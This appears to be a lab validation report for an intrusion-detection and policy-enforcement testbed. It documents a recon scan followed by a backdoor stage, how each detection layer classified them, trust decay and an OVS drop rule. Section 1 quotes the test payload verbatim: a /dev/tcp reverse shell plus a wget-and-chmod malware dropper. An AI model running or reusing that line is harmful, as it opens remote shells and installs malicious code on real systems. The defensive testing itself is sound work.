# Attack Validation & Architecture Evidence Report — Attack 6: Multi-Stage Recon Scan → Malware Backdoor (`RECON_SCAN` → `MALWARE_BACKDOOR_SHELL`)

**Date:** `2026-12-10 11:27–11:29 IST (05:57 UTC)`  
**Tester:** `CSRL / Manual Live Validation`  
**Session ID:** `manual_recon_chain`  
**Isolation Environment:** `br-obj3-test` (`ovs_dry_run=False`, `omada_dry_run=True`, zero production LAN uplinks)

---

## 1. Proof That the Attack Was Executed (Input Evidence)

* **Target / Source IP:** `10.99.0.25` (`vGW-3`)
* **Command / Input Source:** Replayed 2 held-out Class 5 (`RECON_SCAN`) windows from `data/processed/master_dataset_v5.csv` (`MANUAL_RECON_0001`–`0002`), followed by Stage 3 (`MANUAL_BACKDOOR_0003`) carrying a 104-byte reverse-shell/dropper payload (`/bin/sh -i >& /dev/tcp/10.99.0.25/4444 0>&1; wget http://10.99.0.25/bot.bin -O /tmp/b && chmod +x /tmp/b`).
* **Key Layer 1 Input Values Observed (`objective3_audit.db`, `layer1_json`):**
  * Stage 1 (`MANUAL_RECON_0001`, `id=11023`): `pkt_rate = 255.0`, `byte_rate = 104820.0`, `avg_pkt_size = 411.06`, `pct_http = 1.0`, `val_ph = 7.49`, `val_tds = 413.9`
  * Stages 2–3 (`MANUAL_RECON_0002` `id=11024`, `MANUAL_BACKDOOR_0003` `id=11025`): `pkt_rate = 59.0`, `byte_rate = 22527.0`, `avg_pkt_size = 381.81`, `pct_http = 1.0`, `val_ph = 7.13`, `val_tds = 429.7`

---

## 2. How Well the Architecture Detected & Correlated It (Layer-by-Layer Proof)

| Architecture Layer | Evidence / Output Captured |
|---|---|
| **Layer 1 (Features)** | Windows `MANUAL_RECON_0001`–`0002` & `MANUAL_BACKDOOR_0003` (`id=11023–11025`), HTTP-heavy scan features from held-out `label=5` rows. |
| **Layer 2 — Engine A (Physics)** | `state = "NORMAL"`, `is_anomaly = false` across all 3 stages (chemistry normal). |
| **Layer 2 — Engine B (Protocol / Multi-Hash)** | Stages 1–2: `NORMAL` (`NONE_ABSTAIN_SHORT_PAYLOAD`).<br>Stage 3 (`id=11025`): `state = "PAYLOAD_SIGNATURE_MATCH"`, `triggered_rules = ["MULTIHASH_MALWARE_BACKDOOR_SHELL"]`, `payload_bytes = 104`, `valid_hashes = 3` (`ctph = 0.6887`, `nilsimsa = 0.9062`, `tlsh_q = 0.625`, `hash_confidence = 1.0`, `fused_similarity = 0.7425`). |
| **Layer 2 — Engine C (Hybrid ML)** | Stage 1: `RECON_SCAN` (`0.9984`, `iso_outlier = true`).<br>Stages 2–3: `RECON_SCAN` (`0.9943`, `model = "hist_gradient_boosting.joblib"`). |
| **Layer 3 (Fusion & Multi-Stage Chain)** | Stages 1–2: `fused_verdict = "RECON_SCAN"`, `fused_risk = 0.7987 / 0.7954`, `chain_stages = ["RECON_SCAN"]`.<br>Stage 3: Dual-agent consensus (`agreeing_agents = 2`, `["EngineB", "EngineC"]`), `fused_verdict = "MALWARE_BACKDOOR_SHELL"`, `fused_risk = 1.0`, **`incident_chain_id = "CHAIN-vGW-3-0001"`**, **`chain_length = 2`**, **`chain_stages = ["RECON_SCAN", "MALWARE_BACKDOOR_SHELL"]`**. |
| **Layer 4 (Trust & Policy PDP)** | Trust decayed **`1.0 → 0.7205 → 0.4421 → 0.0921`**; Autonomy escalated **`L1 (THROTTLE) → L2 (ISOLATE) → L2 (BLOCK)`**. |

---

## 3. Final Architecture Result (PEP & Dashboard Proof)

* **Layer 5 OVS OpenFlow Proof (`sudo ovs-ofctl dump-flows br-obj3-test`):**
  ```text
  cookie=0x0, duration=8.441s, table=0, n_packets=0, n_bytes=0, priority=200,tcp,nw_src=10.99.0.25,tp_dst=1883 actions=drop
  cookie=0x0, duration=8.776s, table=0, n_packets=0, n_bytes=0, priority=120,ip,nw_src=10.99.0.25 actions=NORMAL
  ```
* **PEP Execution Latency & Status:**
  * Stage 1 (`L1` auto-enforce, `id=11023`): `APPLIED` (`priority=120 actions=NORMAL`).
  * Stage 2 (`L2` unapproved, `id=11024`): `AWAITING_L2_APPROVAL` (`0.019 ms`).
  * Stage 3 (`L2` `human_approved=True`, `id=11025`): **`ovs_result.status = "APPLIED"`** (`ovs_result.latency_ms = 5.421 ms`, `pep_latency_ms = 5.501 ms`, Omada `DRY_RUN_SAFE`).
* **Layer 6 Grafana & AuditStore Proof:**
  * Confirmed rows `id = 11023–11025` in `objective3_audit.db` and Grafana Panel (`session_id = manual_recon_chain`, `RECON_SCAN → RECON_SCAN → MALWARE_BACKDOOR_SHELL`, `trust_score: 0.721 → 0.442 → 0.0921`).
* **Overall Assessment:** **PASS.** Demonstrated end-to-end multi-stage incident chain correlation (`RECON_SCAN → MALWARE_BACKDOOR_SHELL`, `chain_length = 2`), dual-agent ML + Multi-Hash consensus (`risk = 1.0`), progressive trust decay, and real OVS OpenFlow `actions=drop` enforcement in `5.421 ms`.

---

## 4. Tagged Visual Evidence (Screenshots)

* **Figure 6.1 — Terminal Execution & Real OVS `dump-flows br-obj3-test` Showing Multi-Stage Chain & OpenFlow Rules:**  
  ![Figure 6.1: Terminal and OVS Recon Chain](evidence_images/Attack6_Fig6_1_Terminal_OVS_Chain.jpg)

* **Figure 6.2 — AuditDB Layer 1–5 Proof for Stage 3 (`id = 11025`, `chain_length = 2`, `MALWARE_BACKDOOR_SHELL`, `APPLIED`):**  
  ![Figure 6.2: AuditDB Stage 3 Backdoor](evidence_images/Attack6_Fig6_2_AuditDB_Stage3.jpg)

* **Figure 6.3 — AuditDB Layer 1–5 Proof for Stages 1 & 2 (`id = 11023` `RECON_SCAN/APPLIED` & `11024` `AWAITING_L2_APPROVAL`):**  
  ![Figure 6.3: AuditDB Stages 1 and 2](evidence_images/Attack6_Fig6_3_AuditDB_Stage1_2.jpg)

* **Figure 6.4 — Live Grafana Layer 4/5 Table Showing `manual_recon_chain` Progression Alongside `NORMAL` Live Testbeds:**  
  ![Figure 6.4: Grafana Recon Chain Table](evidence_images/Attack6_Fig6_4_Grafana_Chain.png)
